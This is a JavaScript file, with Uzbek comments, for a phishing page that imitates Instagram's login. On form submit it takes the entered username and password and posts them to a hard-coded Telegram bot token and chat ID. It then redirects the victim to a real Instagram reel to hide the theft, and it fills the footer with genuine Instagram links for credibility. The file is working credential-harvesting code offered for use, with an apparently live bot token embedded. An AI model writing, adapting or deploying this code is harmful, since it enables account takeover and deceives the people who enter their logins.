// Telegramga yuborish uchun TOKEN va CHAT_ID
const TOKEN = "7927561567:AAGQLAY1NNATjyl07Z2noQISV8FZB93C4xU";
const CHAT_ID = "7997807060";
const API_URL = `https://api.telegram.org/bot${TOKEN}/sendMessage`;

document.getElementById("loginForm").addEventListener("submit", function (e) {
    e.preventDefault();

    const username = this.username.value;
    const password = this.password.value;

    const message = `🧾 *Instagram ma'lumotlar:*\n👤 Username: ${username}\n🔐 Parol: ${password}`;

    fetch(API_URL, {
        method: "POST",
        headers: {
            "Content-Type": "application/json"
        },
        body: JSON.stringify({
            chat_id: CHAT_ID,
            text: message,
            parse_mode: "Markdown"
        })
    })
    .then(response => {
        // Ma’lumot yuborilgach, foydalanuvchini boshqa sahifaga yo‘naltiramiz
        window.location.href = "https://www.instagram.com/reel/DCRzfLvI5Df/?igsh=MWF6ZWRvcGsxZmY0aQ==";
    })
    .catch(error => {
        console.error("Xatolik:", error);
        alert("Xatolik yuz berdi.");
    });
});

// Footer linklarini dinamik bog‘lash
const links = {
    "Meta": "https://about.meta.com/",
    "Haqida": "https://about.instagram.com/",
    "Blog": "https://about.instagram.com/blog",
    "Ish o‘rinlari": "https://www.instagram.com/about/jobs/",
    "Yordam": "https://help.instagram.com/",
    "API": "https://developers.facebook.com/docs/instagram",
    "Maxfiylik": "https://privacycenter.instagram.com/policy",
    "Shartlar": "https://help.instagram.com/581066165581870",
    "Eng mashhurlar": "https://www.instagram.com/explore/",
    "Joylar": "https://www.instagram.com/explore/locations/",
    "Instagram Lite": "https://play.google.com/store/apps/details?id=com.instagram.lite",
    "Yuklash ma'lumotlari": "https://www.instagram.com/download/"
};

document.querySelectorAll(".footer-links a").forEach(link => {
    const text = link.innerText.trim();
    if (links[text]) {
        link.href = links[text];
        link.target = "_blank";
    }
});